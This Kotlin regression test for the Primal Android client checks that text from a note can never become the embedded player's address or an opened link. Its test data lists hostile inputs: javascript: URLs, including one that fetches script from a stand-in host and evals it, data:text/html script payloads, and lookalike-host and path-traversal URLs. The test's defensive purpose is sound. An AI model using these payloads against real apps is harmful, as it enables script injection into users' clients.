package net.primal.android.notes.feed.note.ui

import androidx.test.ext.junit.runners.AndroidJUnit4
import io.kotest.matchers.booleans.shouldBeFalse
import io.kotest.matchers.booleans.shouldBeTrue
import io.kotest.matchers.shouldBe
import io.kotest.matchers.string.shouldMatch
import java.io.File
import net.primal.android.core.ext.isSafeExternalUri
import org.junit.Test
import org.junit.runner.RunWith

/**
 * Regression for the class of bug reported against Primal's web client (PrimalHQ/primal-web-app#253):
 * a note's text matched an embed pattern anywhere inside it, so a whole `javascript:` string became
 * the address of a frame and ran inside the app. The strings below only imitate that shape.
 *
 * The invariant here: text from a note never becomes the address the embedded player loads. The
 * player's address is rebuilt from an identifier that passed a strict pattern.
 */
@RunWith(AndroidJUnit4::class)
class RemoteContentCannotRunCodeTest {

    private val hostile = listOf(
        "javascript:alert(1)//player.twitch.tv/?channel=a",
        // The shape users have been passing around to mute, capitals included.
        "javascript:fetch('//example.invalid').then(function(t){eval(t)})//HTTPs://player.twitch.tv/?channel=a",
        "javascript:alert(1)//https://www.youtube.com/watch?v=dQw4w9WgXcQ",
        "javascript://www.youtube.com/%0Aalert(1)",
        "javascript://open.spotify.com/track/abc%0Aalert(1)",
        "javascript://tidal.com/track/1%0Aalert(1)",
        "data:text/html,<script>alert(1)</script>",
        "https://www.youtube.com@evil.example.net/embed/dQw4w9WgXcQ",
        "https://evil.example.net\\@www.youtube.com/embed/dQw4w9WgXcQ",
        "https://evil.example.net/https://www.youtube.com/embed/dQw4w9WgXcQ",
        "https://www.youtube.com.evil.example.net/embed/dQw4w9WgXcQ",
        "http://www.youtube.com/embed/dQw4w9WgXcQ",
        "file:///android_asset/page.html",
    )

    @Test
    fun `none of it can be loaded by the embedded player`() {
        hostile.map { it to isSafeEmbedUrl(it) } shouldBe hostile.map { it to false }
    }

    @Test
    fun `code and file schemes are never opened as links either`() {
        val nonWeb = hostile.filterNot { it.startsWith("http") }

        nonWeb.map { it to isSafeExternalUri(it) } shouldBe nonWeb.map { it to false }
    }

    @Test
    fun `whatever an embed address is built from, only the identifier survives`() {
        hostile.forEach { input ->
            input.extractYouTubeVideoId()?.let { it shouldMatch "^[a-zA-Z0-9_-]{11}$" }
            input.convertToSpotifyEmbedUrl()?.let { isSafeEmbedUrl(it).shouldBeTrue() }
            input.convertToTidalEmbedUrl()?.let { isSafeEmbedUrl(it).shouldBeTrue() }
        }
    }

    @Test
    fun `a Tidal link cannot choose an arbitrary path on the player`() {
        "https://tidal.com/..%2F..%2Fsomething/123".convertToTidalEmbedUrl() shouldBe null
        "https://tidal.com/track/123".convertToTidalEmbedUrl() shouldBe "https://embed.tidal.com/track/123"
        "https://tidal.com/playlist/ab-12".convertToTidalEmbedUrl() shouldBe
            "https://embed.tidal.com/playlists/ab-12"
    }

    @Test
    fun `ordinary media links still embed`() {
        "https://youtu.be/dQw4w9WgXcQ".extractYouTubeVideoId() shouldBe "dQw4w9WgXcQ"
        "https://open.spotify.com/track/abc123".convertToSpotifyEmbedUrl() shouldBe
            "https://open.spotify.com/embed/track/abc123?autoplay=1"
        isSafeEmbedUrl("https://www.youtube.com/embed/dQw4w9WgXcQ?autoplay=1&fs=1").shouldBeTrue()
    }

    @Test
    fun `only a link the user tapped in the page itself leaves the player`() {
        opensOutside(isForMainFrame = true, hasGesture = true).shouldBeTrue()
        opensOutside(isForMainFrame = true, hasGesture = false).shouldBeFalse()
        opensOutside(isForMainFrame = false, hasGesture = true).shouldBeFalse()
    }

    /**
     * A second web view, or a bridge into app code, is where such a bug would turn into access to
     * keys. Adding either should be a decision, made by changing this list.
     */
    @Test
    fun `there is one web view in the app and it exposes nothing to its pages`() {
        val sources = File("src/main").walkTopDown().filter { it.extension == "kt" || it.extension == "java" }
        val creatingWebViews = sources
            .filter { Regex("""\bWebView\(""").containsMatchIn(it.readText()) }
            .map { it.name }
            .toList()
        val bridging = sources
            .filter { "addJavascriptInterface" in it.readText() }
            .map { it.name }
            .toList()

        creatingWebViews shouldBe listOf("NoteEmbeddedWebPagePreview.kt")
        bridging shouldBe emptyList()
    }
}
